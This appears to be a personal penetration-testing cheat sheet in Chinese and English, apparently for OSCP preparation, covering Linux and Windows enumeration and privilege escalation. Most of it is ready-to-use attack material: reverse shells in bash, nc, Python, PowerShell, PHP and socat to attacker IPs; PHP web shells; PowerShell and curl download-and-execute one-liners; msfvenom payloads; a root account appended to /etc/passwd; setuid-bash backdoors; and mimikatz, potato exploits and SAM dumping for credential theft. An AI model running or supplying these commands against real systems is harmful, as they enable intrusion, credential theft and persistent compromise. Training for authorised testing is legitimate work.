john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt # john爆破压缩包hash


pfx!
pfx2john legacyy_dev_auth.pfx > pfx.hash                    # 提取 PFX 哈希，供 John 破解文件密码
openssl pkcs12 -in legacyy_dev_auth.pfx -nocerts -out key.pem -nodes  # 提取私钥
openssl pkcs12 -in legacyy_dev_auth.pfx -nokeys -out cert.pem          # 提取证书
evil-winrm -i 10.10.11.152 -c cert.pem -k key.pem -S                   #用提取到的证书链接

auto_emuluate!

无落地
powershell -ep bypass -c "IEX(New-Object Net.WebClient).DownloadString('http://192.168.184.71/PrivescCheck.ps1'); Invoke-PrivescCheck"

powershell IEX(New‑Object Net.WebClient).DownloadString('http://xxx/Invoke‑PowerShellTcp.ps1');Invoke‑PowerShellTcp -Reverse -IPAddress xxx -Port 4444
# DownloadString 和 DownloadFile ， 前者落地，后者不落地

powershell "(New-Object System.Net.WebClient).DownloadFile('http://10.8.xxx.xxx:8000/shell.exe','C:\Windows\Temp\shell.exe');Start-Process C:\Windows\Temp\shell.exe"
powershell IEX(New-Object Net.WebClient).DownloadFile('http://10.8.xxx.xxx:8000/shell.exe','C:\Windows\Temp\shell.exe');C:\Windows\Temp\shell.exe
#
wget https://raw.githubusercontent.com/samratashok/nishang/refs/heads/master/Shells/Invoke-PowerShellTcp.ps1 # 这个是高频payload


bash <(curl http://192.168.184.71/LinEnum.sh )
bash <(wget -qO- http://192.168.45.229/LinEnum.sh)

落地
powershell -ep bypass -c ". .\PrivescCheck.ps1; Invoke-PrivescCheck"

---

## 03. Linux 本地枚举与提权

### 03. PRIVILEGE ESCALATION!

03.01 LINUX!

#### BASIC ENUMERATION

whoami
id
hostname
cat /etc/os-release
cat /etc/issue
uname -a
uname -r
arch
cat /etc/passwd
ls -l /home
sudo -l
env
groups
ps -ef
ps aux
ps axf                                    f forest
ip addr
ip route
ss -antup                            # ! Take with sudo can show the process name 
ss -lntup                             TCP UDP LISTEN PID NUMERIC
netstat -lntup
netstat -antup

lsof -i -P -n                         Show process  -i  网络相关  -P  端口显示数字  -n  IP 显示数字
lsof -i -P -n | grep LISTEN
lsof -i :8080
arp -a
dpkg -l
dpkg -l | less
apt list --installed 2>/dev/null
ls -la /tmp
ls -la /opt
ls -la /var/tmp
ls -la /dev/shm

NOTE: Start with identity, OS/kernel, users, groups, sudo, processes, network and installed software.

#### SUID / CAPABILITIES

find / -perm -4000 -type f 2>/dev/null
find / -type f -perm -04000 -ls 2>/dev/null
find / -perm -u=s -type f 2>/dev/null
find / -perm -g=s -type f 2>/dev/null
getcap -r / 2>/dev/null
/usr/sbin/getcap -r / 2>/dev/null

NOTE: SUID → executables running with owner privileges. Capabilities → check for unusual/high-impact capabilities.

#### WRITABLE FILES / PATH

find / -writable 2>/dev/null | cut -d "/" -f 2,3 | grep -v proc | sort -u
find / -executable -type f 2>/dev/null | cut -d "/" -f 2,3 | grep -v proc | sort -u
echo $PATH          # 
export PATH=my_own:$PATH  #发现一个需要执行的程序/脚本,  程序使用了相对命令，例如 backup / service / tar,  它没有使用绝对路径，例如 /usr/bin/tar
env
cat .bashrc

NOTE: Prioritize writable locations such as /opt, /usr/local/bin, /var/www, /tmp, /home and custom scripts.

#### CRON

#sudo crontab -l
crontab -l 
cat /etc/crontab
ls -la /etc/cron.*
grep -R "" /etc/cron* 2>/dev/null
grep "CRON" /var/log/syslog

NOTE: Look for scheduled scripts/binaries that are writable by the current user or executed with higher privileges.

#### PROCESS / CREDENTIAL DISCOVERY

ps aux
ps aux | grep '^root'
ps aux | grep -i root
watch -n 1 "ps -aux | grep pass"
ls -la ~/.ssh
cat ~/.ssh/id_rsa
ssh2john id_rsa > ssh.hash                                          # 1. 提取hash
john --wordlist=/usr/share/wordlists/rockyou.txt ssh.hash	    # 2. 字典破解passphrase

NOTE: Check privileged processes, command lines, environment/configuration, SSH keys and accidentally exposed credentials.

#### PASSWD / FILE PERMISSIONS

ls -l /etc/passwd
openssl passwd -1 -salt mysalt mypasswd
echo 'new:XXXXXXXXXXXXXXXXXXXXXX:0:0:new:/root:/bin/bash' >> /etc/passwd
echo 'new:$1$mysalt$/zF5qxdfZaZYHW7P3b8VA1:0:0:new:/root:/bin/bash' >> /etc/passwd
密码是 mypasswd

NOTE: Source notes this path when /etc/passwd is writable; generated password hash format and manual entry are retained as source material.

#### SHELL / REVERSE SHELL
cat /etc/shells   
    STEP 1: python3 -c 'import pty;pty.spawn("/bin/bash")'
    STEP 2: export TERM=xterm
    STEP 3: Ctrl + Z 
    STEP 4: stty raw -echo; fg 
     
    stty -a  
    stty rows  200          
    stty cols  200
    
BASH: bash -c 'bash -i >& /dev/tcp/$LHOST/$LPORT 0>&1'  
nc $LHOST $LPORT -e /bin/bash           nc -h  没有 -e，可以尝试经典 FIFO 
nc $LHOST $LPORT -e /bin/sh             -e 可以直接让网络连接启动任意程序，存在明显的安全风险。
rm /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc 192.168.140.43 4444 > /tmp/f   ==reverse shell
mkfifo /tmp/f; nc -lvnp <PORT> < /tmp/f | /bin/sh >/tmp/f 2>&1; rm /tmp/f             == bing shell
WEB CMD: <?php system($_GET["cmd"]); ?>                        system()     → execute → output directly + return status
         <?php echo shell_exec($_GET["cmd"]); ?>               shell_exec() → execute → return output 兼容性更高
        
  
              
         
REVERSE SHELL ==  CHECK IT FIRST which python,python3,bash,perl,nc,socat,ruby
PYTHON3: python3 -c 'import socket,os,pty;s=socket.socket();s.connect(("$LHOST",$LPORT));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];pty.spawn("/bin/bash")'
powershell -c "$client = New-Object System.Net.Sockets.TCPClient('<ip>',<port>);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"
PHP: php -r '$s=fsockopen("$LHOST",$LPORT);exec("/bin/sh -i <&3 >&3 2>&3");'
SOCAT: socat TCP:$LHOST:$LPORT EXEC:/bin/bash,pty,stderr,setsid,sigint,sane
LOOK FOR: bash | python3 | php | perl | ruby | nc | socat
NEXT: connection → identify shell → stabilize TTY → enumerate

#### MULTI/HANDLER
    START: msfconsole
    MODULE: use exploit/multi/handler
    PAYLOAD: set payload $PAYLOAD
    LHOST: set LHOST $LHOST
    LPORT: set LPORT $LPORT
    CHECK: show options
    RUN: run                  exploit -j  == running as a job in the background
    BACKGROUND: Ctrl+Z
    STOP: jobs -K              sessions 1      jobs <number>
    LOOK FOR: PAYLOAD 必须与目标 Payload 匹配；LHOST = Kali 回连 IP；LPORT = Kali 监听端口
    NEXT: handler → wait for connection → session → interact
    
#### METERPRETER
	 ? / help          # 查看所有命令
	background / bg   # 会话后台（回到msf）
	sessions -i N     # msf里切回会话N
	exit / quit       # 关闭当前meterpreter会话
	ps                # 列出进程 PID/程序名/用户
	getprivs          # 查看当前启用权限
	migrate PID       # 迁移到指定进程（explorer.exe常用）
	kill PID          # 杀掉进程

post/multi/recon/local_exploit_suggester
	hashdump          # 导出SAM哈希
	load kiwi         # 加载mimikatz（kiwi）
	creds_all         # 抓取内存所有凭证
	lsa_dump_sam
	lsa_dump_secrets

#### MSFVENOM
    LIST PAYLOADS: msfvenom -l payloads
    LIST FORMATS: msfvenom --help-formats
    SEARCH PAYLOAD: msfvenom -l payloads | grep -Ei 'linux|windows|reverse|meterpreter'
    LINUX ELF: msfvenom -p linux/x64/shell_reverse_tcp LHOST=$LHOST LPORT=$LPORT -f elf -o $FILE
    WINDOWS EXE: msfvenom -p windows/x64/shell_reverse_tcp LHOST=$LHOST LPORT=$LPORT -f exe -o $FILE
    WINDOWS METERPRETER: msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=$LHOST LPORT=$LPORT -f exe -o $FILE
    PHP: msfvenom -p php/meterpreter/reverse_tcp LHOST=$LHOST LPORT=$LPORT -f raw -o $FILE
    ASPX: msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=$LHOST LPORT=$LPORT -f aspx -o $FILE
    JSP: msfvenom -p java/jsp_shell_reverse_tcp LHOST=$LHOST LPORT=$LPORT -f raw -o $FILE
    WAR: msfvenom -p java/jsp_shell_reverse_tcp LHOST=$LHOST LPORT=$LPORT -f war -o $FILE
    ENCODE: msfvenom -p $PAYLOAD LHOST=$LHOST LPORT=$LPORT -e $ENCODER -f $FORMAT -o $FILE
    PAYLOAD INFO: msfvenom -p $PAYLOAD --payload-options
    HANDLER: use exploit/multi/handler; set payload $PAYLOAD; set LHOST $LHOST; set LPORT $LPORT; run
    LOOK FOR: target OS → architecture → available interpreter/file format → payload → LHOST/LPORT
    NEXT: transfer payload → execute on target → receive connection → stabilize → enumerate

-f exe          Windows EXE          # Windows 可执行文件
-f exe-service  Windows Service EXE  # Windows 服务
-f dll          Windows DLL          # DLL 加载 / Hijacking
-f elf          Linux ELF            # Linux 可执行文件
-f raw          Raw Payload          # 原始数据 / Shellcode
-f aspx         ASP.NET              # IIS 环境
-f war          Java WAR             # Tomcat 部署
-f ps1          PowerShell           # PowerShell 脚本
-f python       Python               # Python 环境
-f c            C Code               # C 语言源码
-f msi          Windows Installer    # Windows 安装包
-f vbs          VBScript             # Windows 脚本


NFS!   port 111 2049

showmount -e $IP
mkdir -p /tmp/nfs
sudo mount -o rw $IP:/tmp /tmp/nfs                             # 这三条命令 分别试试
sudo mount -t nfs -o $IP:/site_backups /tmp/nfs
sudo mount -t nfs -o vers=4 $IP:/site_backups /tmp/nfs
sudo mount -t nfs -o vers=4,nolock $IP:/site_backups /tmp/nfs

mount
cat /etc/fstab
lsblk
lsmod

#### EXPLOIT SUGGESTERS

wget https://raw.githubusercontent.com/mzet-/linux-exploit-suggester/master/linux-exploit-suggester.sh -O les.sh
wget https://github.com/carlospolop/PEASS-ng/releases/latest/download/linpeas.sh -O linpeas.sh
sh linpeas.sh
sh linpeas.sh > linpeas_output.txt
bash linpeas.sh > linpeas.txt 2>&1

grep -i "sudo" linpeas.txt
grep -i "suid" linpeas.txt
grep -i "capab" linpeas.txt
grep -i "cron" linpeas.txt
grep -i "writable" linpeas.txt
grep -iE "password|sudo|suid|capab|cron|writable" linpeas.txt
grep -i "password" linpeas.txt

NOTE: LinPEAS output can be searched by sudo, SUID, capabilities, cron, writable and password-related keywords.

#### PWNKIT

sh -c "$(curl -fsSL https://raw.githubusercontent.com/ly4k/PwnKit/main/PwnKit.sh)"
NOTE: Source associates this with PwnKit / CVE-2021-4034.

---

## 04. Windows 本地枚举与提权

OSCP QUICK REFERENCE — WD
============================

### 01. IDENTITY!

whoami
whoami /user
whoami /all
echo %USERNAME%                          powershell : $env:USERNAME    USERDOMAIN   COMPUTERNAME
echo %USERDOMAIN%
echo %COMPUTERNAME% 
 echo %USERPROFILE%		      C:\Users\john	
echo %PATH%                           Unquoted / PATH-related privilege escalation opportunities
	C:\Windows\System32;
	C:\Windows;
	C:\Program Files\Python;
	C:\Tools;                !!!!
set             当前 CMD 环境变量
	DB_SERVER=10.10.10.20
	DB_USER=appuser
	API_KEY=xxxxxxxx
	BACKUP_PATH=\\10.10.10.30\backup

NOTE: Establish the current account, SID, domain/workgroup context and overall token information before deeper enumeration.

### 02. SYSTEM!

hostname
ver
systeminfo                              /fo   TABLE/TABLE/LIST         官方文档支持三种格式
systeminfo | findstr                  /B 从每一行的开头匹配  /C:"OS Name" /C:"OS Version"          只找以 OS Name 或 OS Version 开头的行
systeminfo | findstr /B /C:"OS Name" /C:"OS Version" /C:"System Type" /C:"System Name" /C:"Domain"
Get-ComputerInfo
Get-CimInstance Win32_OperatingSystem | Select-Object Caption,Version,BuildNumber,OSArchitecture

NOTE: Identify hostname, Windows version/build and architecture. Prefer systeminfo/Get-ComputerInfo when more detail is needed.

### 03. PRIVILEGES & GROUPS!

whoami /priv
whoami /groups
net user                      for local machine only    /     net user /domain
net user $USER
net group /domain           and then   --   net group "Domain Admins" /domain
net localgroup                
net localgroup administrators
Get-LocalUser
Get-LocalGroup
Get-LocalGroupMember Administrators
net accounts			looking for policy

NOTE: Separate the questions: who am I → what privileges do I have → what groups do I belong to → which users/groups have local Administrator access.
NOTE: `net localgroup administrators` can show local users as well as domain users/groups that were added to the local Administrators group.

4. PROCESSES!    看服务正在运行--运行
==============

tasklist
tasklist /v         `/v`：详细信息         `/svc`：进程对应的服务名
tasklist /svc        /svc    serve
tasklist /fi "imagename eq httpd.exe"

Get-Process 
Get-Process explorer    or  Get-Process -Name explorer               ==== `explorer`：**Windows 资源管理器进程**
Get-Process | Select-Object Name,Id                                  ==== **会列出本机当前全部正在运行的进程**，但**只展示 Name（进程名）、Id（PID）这两列**
Get-Process -Id $PID

Get-CimInstance Win32_Process | Select-Object Name,ProcessId,ExecutablePath       CIM/WMI（Win32_Process 类）
Get-CimInstance Win32_Process | Select-Object Name,ProcessId,CommandLine
Name       ProcessId   CommandLine
----       ---------   -----------
backup.exe 4216        C:\Backup\backup.exe -user admin -pass P@ssw0rd

Get-CimInstance Win32_Process | Select-Object Name,ProcessId,ExecutablePath,CommandLine   (put them together)
Select-Object     ParentProcessId,ProcessId,

NOTE: Look for unusual processes, interesting executable paths, privileged applications and processes associated with third-party software.

5. SERVICES!    服务的配置--静态
=============

Get-Service
Get-Service | Where-Object {$_.Status -eq "Running"}                     check running
Get-Service -Name $SERVICE                     check  specific


Get-CimInstance Win32_Service                         =========Get-CimInstance = 现代 WMI 查询工具，主打跨机器远程、WQL 底层过滤、调用对象方法,依赖 WinRM 远程通信
Get-CimInstance win32_service | Select Name,State,PathName,ProcessId
Get-CimInstance win32_service | Select Name,StartName,State,PathName          StartName = 用谁的身份运行    PathName = 执行什么
icacls "C:\Program Files\Backup\backup.exe"           test PathName
Get-CimInstance win32_service | Select Name,StartMode                           StartMode = 什么时候启动
Get-CimInstance win32_service | Select Name,StartMode | Where-Object {$_.Name -like 'mysql'}  
Get-CimInstance Win32_Service -Filter "Name='Spooler'"               |xxxxxx       ## 源头筛选，只返回spooler
Get-CimInstance Win32_Service | Where-Object {$_.Name -eq 'Spooler'}        ## 全量取回，本地再筛选 
Get-CimInstance Win32_Service | Where-Object {$_.StartName -eq "LocalSystem"} 
$Service = Get-CimInstance Win32_Service -Filter "Name='Backup'"
$Service | Format-List *   `Format-List`（别名 `fl`）：**以列表形式输出**（一行一个属性，不像 table 那种多列并排）


sc query state= all    中间的空格很重要
sc query $SERVICE       # $SERVICE   这里需要的是display name 后面的 service.exe 并不准
sc.exe qc $SERVICE     qc 读取注册表里面保存的服务**静态配置**   **这个信息 sc query 给不了，必须 sc qc**   `sc qc`：**它怎么配置的**（路径、账号）
icacls "C:\Path\service.exe" /grant USERNAME:F       给 USERNAME 用户授予 service.exe 文件【完全控制权限】

NOTE: Key fields → StartName, State, StartMode, PathName. Prioritize unusual/third-party services and services running as LocalSystem or another high-privilege account.

### 06. SERVICE PERMISSIONS!

Get-CimInstance  win32_service | Select Name,State,PathName
icacls "C:\path\to\service.exe"
icacls "C:\path\to\service-directory"
Get-Acl "C:\path\to\service.exe"
Get-Acl "C:\path\to\service-directory"
.\accesschk.exe /accepteula -uwdq "C:\"               检查 C:\ 根目录，只列出有写权限的账号，屏蔽报错、精简输出，不递归扫描子文件夹   
                                                         AccessChk 是微软 Sysinternals 工具，**专门查【SCM 服务对象的有效权限】**  必须单独下载
accesschk.exe -uwcqv "testuser" Spooler                  输出里重点看：**`SERVICE_CHANGE_CONFIG`**
accesschk.exe -uwcqv "Authenticated Users" * -c          常用变体（批量扫描所有服务，找普通用户有写权限的服务）

powershell -ep bypass       user PowerUp.ps1   to pick the modifiable  
. .\PowerUp.ps1
Get-ModifiableServiceFile

NOTE: Service path → identify service account → check file/directory permissions. A writable executable or relevant directory used by a high-privilege service can create a privilege-escalation condition.

### 07. SCHEDULED TASKS!

schtasks /query /fo LIST /v | findstr /i "$NAME"
schtasks /query /fo CSV /v
schtasks /query /tn "\TASKNAME" /fo LIST /v            tn = taskname 
schtasks /query /fo list /v | findstr /i "$NAME"

Get-ScheduledTask
Get-ScheduledTask | Select-Object TaskName,TaskPath,State
Get-ScheduledTask | Select-Object TaskName,Principal
Get-ScheduledTask -TaskName "TASKNAME" | Get-ScheduledTaskInfo
(Get-ScheduledTask -TaskName "TASKNAME").Actions
(Get-ScheduledTask -TaskName "TASKNAME").Principal
(Get-ScheduledTask -TaskName "TASKNAME").Triggers

$Task = Get-ScheduledTask -TaskName "TASK"
$Task.Actions

Check Task Binary Permissions
icacls "C:\Path\TASK.exe"
icacls "C:\Path\TASK.ps1"
icacls "C:\Scripts\backup.ps1"                 modify
NOTE: Check Run As User, task action, executable/script path and whether the current user can modify the executed file or its path.

### 08. FILES & DIRECTORIES & Unquoted Path!
========================
dir 递归列出路径
dir /a       :: 显示所有文件
dir /ah      :: 只显示隐藏文件
dir /as      :: 只显示系统文件
dir /a     连隐藏 / 系统项目一起看
dir C:\Users
dir C:\Users\$USER /a
dir C:\Users\$USER\Desktop /a
dir C:\Users\$USER\Documents /a
dir C:\Users\$USER\Downloads /a
dir C:\ProgramData /a
dir /s                           `/s` = recursive，递归遍历当前目录 + 所有子文件夹                        dir C:\ /s /b 2>nul



dir C:\Users\john /s /b                                /b  bare format 只输出路径
	C:\Users\john\Desktop\notes.txt
	C:\Users\john\Documents\passwords.txt
	C:\Users\john\Downloads\backup.zip
dir /s /b | findstr /i password                          
C:\Users\john\Documents\passwords.txt
C:\Users\john\Desktop\old_password.txt
findstr /si "password" *.txt
dir /s /b 2>nul | findstr /i "password credential secret config"            Useful combination
Get-ChildItem C:\Users -Force
Get-ChildItem C:\ProgramData -Force
Get-CimInstance Win32_Service | Where-Object {$_.PathName -match "\s"} | Select-Object Name,StartName,PathName    #自动找包含空格的 Service Path
Get-CimInstance Win32_Service | Where-Object {$_.PathName -and $_.PathName -notlike 'C:\Windows*' -and $_.PathName -notmatch '^"'} | Select Name,PathName

wmic service get name,displayname,pathname,startmode   #cmd 命令 枚举所有服务
wmic service get name,displayname,pathname,startmode | findstr /i "auto" | findstr /i /v "C:\Windows"

 xx  | findstr /i "IObit ASCService Advanced"

icacls "C:\Path"


NOTE: Prioritize user profiles, Desktop, Documents, Downloads, AppData, ProgramData and application directories.

000 DLL Hijacking & PATH Hijacking!
=================================== 
tasklist        =Get-Process
tasklist /m    列出所有正在运行的进程，并且显示每个进程加载的所有 DLL 模块
wmic process get name,processid,executablepath     新版 Windows11 24H2/25H2：微软已经彻底移除 wmic.exe
Get-CimInstance Win32_Process | Select-Object Name,ProcessId,ExecutablePath   eq the last one 
procmon.exe /Quiet

### 09. SENSITIVE FILE DISCOVERY!
Get-ChildItem  等价于 `dir`
Get-ChildItem C:\ -Include *.txt,*.ini,*.xml,*.config,*.kdbx -File -Recurse -ErrorAction SilentlyContinue    `.kdbx` = **KeePass 2.x 的加密密码数据库文件**
Get-ChildItem C:\ -Include *.bak,*.old,*.backup,*.zip,*.7z,*.rar -File -Recurse -ErrorAction SilentlyContinue
Get-ChildItem -Path C:\Users -Include *.txt,*.ini,*.xml,*.config,*.kdbx -File -Recurse -ErrorAction SilentlyContinue
Get-ChildItem -Path C:\ProgramData -Include *.txt,*.ini,*.xml,*.config -File -Recurse -ErrorAction SilentlyContinue
Get-ChildItem C:\ -File -Recurse -ErrorAction SilentlyContinue | Select-String -Pattern 'password|passwd|pwd|secret|token|apikey|api_key'

dir C:\ /s /b 2>nul | findstr /i "password passwd credential config backup"
dir C:\ /s /b 2>nul | findstr /i "\.config$ \.ini$ \.xml$ \.bak$ \.txt$"

NOTE: High-value locations → C:\Users, C:\ProgramData, C:\inetpub, C:\xampp, C:\Apache, C:\Windows\Temp and custom application directories.
NOTE: Search for likely sensitive files first; broad content searches can be slow and noisy.

### 10. OTHER USER ACCESS!

net user
Get-LocalUser
dir C:\Users
icacls "C:\Users\<OTHER_USER>"
dir "C:\Users\<OTHER_USER>" /a

NOTE: Determine whether other user profile directories or specific files are readable before assuming access to their data.

### 11. FILE PERMISSIONS!

icacls "C:\path\to\file"
icacls "C:\path\to\directory"
Get-Acl "C:\path\to\file"
Get-Acl "C:\path\to\directory"

NOTE: Focus on files/directories involved in services, scheduled tasks, startup mechanisms and other privileged execution paths.

### 12. POWERSHELL HISTORY!

Get-History
(Get-PSReadlineOption).HistorySavePath            获取历史文件路径
Get-Content (Get-PSReadLineOption).HistorySavePath        直接读取全部历史记录（最核心）
type C:\Users\$USER\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt            
type "%APPDATA%\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt"   #仅**用户输入的命令**，**不保存输出**

type C:\Users\Public\Transcripts\transcript01.txt   transcript   【输入命令 + 屏幕输出全部保存】

NOTE: History can expose commands, credentials, paths and operational clues. Treat this as credential/operation-trace discovery rather than basic enumeration.

### 13. STORED CREDENTIALS!

cmdkey /list                 查看当前 Windows Credential Manager 中保存的凭据--SMB/RDP/Remote server/Network resource
     net user svc_backup             found  Password expires: Never

NOTE: Inspect stored Windows credentials and targets; do not assume every listed credential is directly reusable.

### 14. REGISTRY!
reg query HKCU\Software\SimonTatham\PuTTY\Sessions /t REG_SZ /s
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon"
reg query "HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\Environment" /v Path
echo %PATH%

NOTE: Check for stored logon information and PATH-related weaknesses. Validate permissions before treating a writable PATH location as exploitable.

### 15. INSTALLED SOFTWARE!

Get-ItemProperty "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall\*" | Select-Object DisplayName,DisplayVersion
Get-ItemProperty "HKLM:\SOFTWARE\Wow6432Node\Microsoft\Windows\CurrentVersion\Uninstall\*" | Select-Object DisplayName,DisplayVersion
wmic product get name,version    # wmic = WMI Command-line，**wmic.exe 是调用 WMI 底层的 CMD 原生工具**（LOLBin，系统自带）

NOTE: Prioritize unusual, old or third-party software and then investigate its configuration, service relationship and known vulnerabilities.

### 16. NETWORK!

ipconfig /all
route print
netstat -ano                            ----if Found PID , use next command,    | findstr 

netstat -ano | findstr LISTENING
LISTENING
tasklist /FI "PID eq 789"               /fi           只用于 `tasklist`、`taskkill`
	e.g.	Image Name       PID
		=====================
		java.exe         4321              NT AUTHORITY\SYSTEM 
arp -a		                         --------近期在本地网络上解析过的邻居
		Interface: 10.10.10.25
		Internet Address      Physical Address
		10.10.10.1            aa-bb-cc-dd-ee-ff
		10.10.10.10           11-22-33-44-55-66
		10.10.10.50           66-77-88-99-aa-bb	
nslookup example.local 
nslookup contoso.local 10.10.10.10              在 Windows Shell 中尝试 DNS AXFR 区域传送，批量导出 AD 域内所有主机名与 IP 清单用于横向侦察
				
NOTE: Identify interfaces, routes, listening/established connections and possible access to additional networks.

### 17. SERVICE PATH / UNQUOTED PATH!

wmic service where name="WindowsScheduler" get name,displayname,pathname,startmode,state  # 精准按服务名查询，附带运行状态
wmic service where displayname="System Scheduler Service" get name,displayname,pathname,startmode  # 精准按显示名称查询

wmic service where "displayname like '%Scheduler%'" get name,displayname,pathname,startmode  # 模糊匹配，名字含Scheduler的服务
wmic service get name,displayname,pathname,startmode | findstr /i "auto" | findstr /i /v "C:\\Windows\\" | findstr /i /v """  # 枚举自动启动、非系统目录、带引号路径的服务（UUP扫描）

NOTE: Look for service paths containing spaces without quotes, then check write permissions on relevant path components before treating it as a privilege-escalation path.

### 18. SERVICE CONTROL!

Start-Service $SERVICE
Stop-Service $SERVICE
sc stop $SERVICENAME && sc start $SERVICENAME
shutdown /r /t 0

NOTE: Use only after identifying a relevant service and understanding its account, startup behavior and permissions.

### 19. RUNAS!

runas /user:Administrator cmd.exe
runas /user:$USER cmd.exe

NOTE: Use when valid alternate credentials are known; verify the resulting account/context rather than assuming a username is privileged.

### 20. REMOTE ACCESS!

xfreerdp /v:$IP /u:$USER /p:'$PASS' /cert:ignore /dynamic-resolution
evil-winrm -i $IP -u $USER -p '$PASS'
evil-winrm -i $IP -u $USER -p '$PASS' -S

NOTE: RDP commonly uses 3389; WinRM commonly uses 5985/5986. Credentials + exposed remote service → test the appropriate access method.

### 21. WINDOWS FLAG SEARCH!

where /r C:\ proof.txt
where /r C:\ local.txt
where python         nc  powershell
dir C:\proof.txt /s /b
dir C:\local.txt /s /b
Get-ChildItem C:\ -Filter proof.txt -Recurse -ErrorAction SilentlyContinue
Get-ChildItem C:\ -Filter local.txt -Recurse -ErrorAction SilentlyContinue

NOTE: `/s` → recursive search; `/b` → bare output.

### 22. PowerUp.ps1!!!
Get-UnquotedService
Write-ServiceBinary -Name 'GammaService' -Path "C:\Program Files\Enterprise Apps\Current.exe"
Restart-Service GammaService

! file transfer!
(New-Object Net.WebClient).DownloadFile("http://192.168.45.241:8000/linpeas.exe","C:\Users\chris\Desktop\linpeas.exe")
Invoke-WebRequest -Uri "http://192.168.45.241:8000/linpeas.exe" -OutFile "C:\Users\chris\Desktop\linpeas.exe" -UseBasicParsing
certutil -urlcache -split -f http://192.168.45.241/winPEAS.exe C:\Users\Public\Desktop\winPEAS.exe   #这个最稳 兼容性最高
certutil -urlcache -split -f http://192.168.45.241/nc.exe
certutil -urlcache -split -f http://192.168.45.241/agent.exe
certutil -urlcache -split -f http://192.168.45.241/mimikatz.exe
certutil -urlcache -split -f http://192.168.45.241/GodPotato-NET4.exe
certutil -urlcache -split -f http://192.168.45.241/Rubeus.exe
certutil -urlcache -split -f http://192.168.45.241/PrintSpoofer64.exe

upload ~/tools/mimikatz.exe



.\GodPotato-NET4.exe -cmd "cmd /c  C:\Users\Administrator\nc.exe 192.168.45.180 4444 -e cmd.exe"  #nc 要绝对路径
GodPotato-NET4.exe -cmd "nc.exe 192.168.45.191 4444 -e cmd.exe"                # 成功过

00 SeImpersonate!!!!

GodPotato.exe -cmd "cmd /c whoami"

提权的时候用 nc.exe
.\nc.exe <IP> <PORT> -e cmd.exe

GodPotato-NET4.exe -cmd "nc.exe 192.168.45.241 4444 -e cmd.exe"

PrintSpoofer64.exe   
PrintSpoofer64.exe -i -c "powershell -ep bypass"        #优先用这个 土豆很多问题
PrintSpoofer64.exe -i -c cmd.exe

00SE seBackupPrivilege ! 

where.exe /r C:\ SAM                          # 可以先查找位置，然后让mimikatz 弄，不用下载一次     一些old的 比ing 的还好用
where.exe /r C:\ SYSTEM	                  # 可以先查找位置，然后让mimikatz 弄，不用下载一次
                                          

reg save hklm\sam sam                     # 通用一键获得  这个是活动系统默认的 并不完全好， 有一些放在 old 的位置， 要自己额外指定的
reg save hklm\system system               # 通用一键获得   reg save hklm\system C:\Users\Public\SYSTEM    #后面加一个路径就可以额外指定 

impacket-secretsdump -sam sam -system system local

# Network & Port! KALI
ss -lntp                 # 查看本机监听端口及对应进程
ss -antp                 # 查看所有 TCP 连接及连接状态

# Process!
ps aux                   # 查看系统运行进程

#### Windows CMD!

ipconfig /all                     :: 查看网卡、IP、DNS、网关等配置
netstat -ano                      :: 查看网络连接、监听端口及 PID , 
route print                       :: 查看路由表

:: Process
tasklist                          :: 查看运行进程
tasklist /FI "PID eq PID"         :: 根据 PID 定位进程

---

## 05. 补充命令与零散技巧（第四份）

### Foothold 命令与脚本

```bash
echo 'c:\\tools\\nc64.exe -e cmd.exe ATTACKER_IP 4444' > C:\\tasks\\schtask.bat
# overwrite

echo -e '#!/bin/bash\\nbash -i >&/dev/tcp/10.10.14.155/4444 0>&1' > monitor.sh
echo -e '#!/bin/bash\nbash -i' > monitor.sh

cat > "$SH" <<'EOF'
#!/bin/bash
bash -i >& /dev/tcp/<KALI_IP>/1337 0>&1
EOF

cat > "$SH" <<'EOF'
#!/bin/bash
chmod u+s /bin/bash
EOF
chmod +x "$SH"

```
printf '%s\n' \
'#!/usr/bin/env python' \
'import os' \
"os.system('chmod u+s /bin/bash')" \
> cleanup.py
```
```
ls -l /bin/bash
bash -p
```


echo -e '#!/bin/bash\\nbash -i' > monitor.sh

nc 192.168.118.5 4444 -e /bin/bash
```

### GDB 与保留有效 UID

```bash
/usr/bin/gdb
/usr/bin/gdb -nx -ex 'python import os; os.execl("/bin/sh", "sh", "-p")' -ex quit
```

`-p` 保留有效 UID；`os.execl` 用新程序替换当前进程。

| 方法 | Import | 调用 |
|---|---|---|
| `os.execl` | `import os` | `os.execl('/bin/bash','bash','-p')` |
| `os.system` | `import os` | `os.system('/bin/bash -p')` |
| `os.execv` | `import os` | `os.execv('/bin/bash',['bash','-p'])` |
| `os.execvp` | `import os` | `os.execvp('bash',['bash','-p'])` |
| `os.execve` | `import os` | `os.execve('/bin/bash',['bash','-p'],os.environ)` |

### PHP Magic Bytes

```bash
echo -e 'GIF89a;\\n' > shell.php
cat php-reverse-shell.php >> shell.php
```

### Restricted Shell、PATH 与 TTY

```text
vi
:set shell=/bin/bash
:shell
```

```bash
export PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
python -c 'import pty; pty.spawn("/bin/bash")'
python3 -c 'import pty; pty.spawn("/bin/bash")'
export PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin:/opt/bin:/opt/sbin:/usr/pkg/bin:/usr/pkg/sbin:/opt/local/bin:/opt/local/sbin:/snap/bin:$HOME/.local/bin:/tmp:/var/tmp:/dev/shm:$HOME/bin:$PATH
export TERM=xterm-256color
alias ll='ls -lsaht --color=auto'
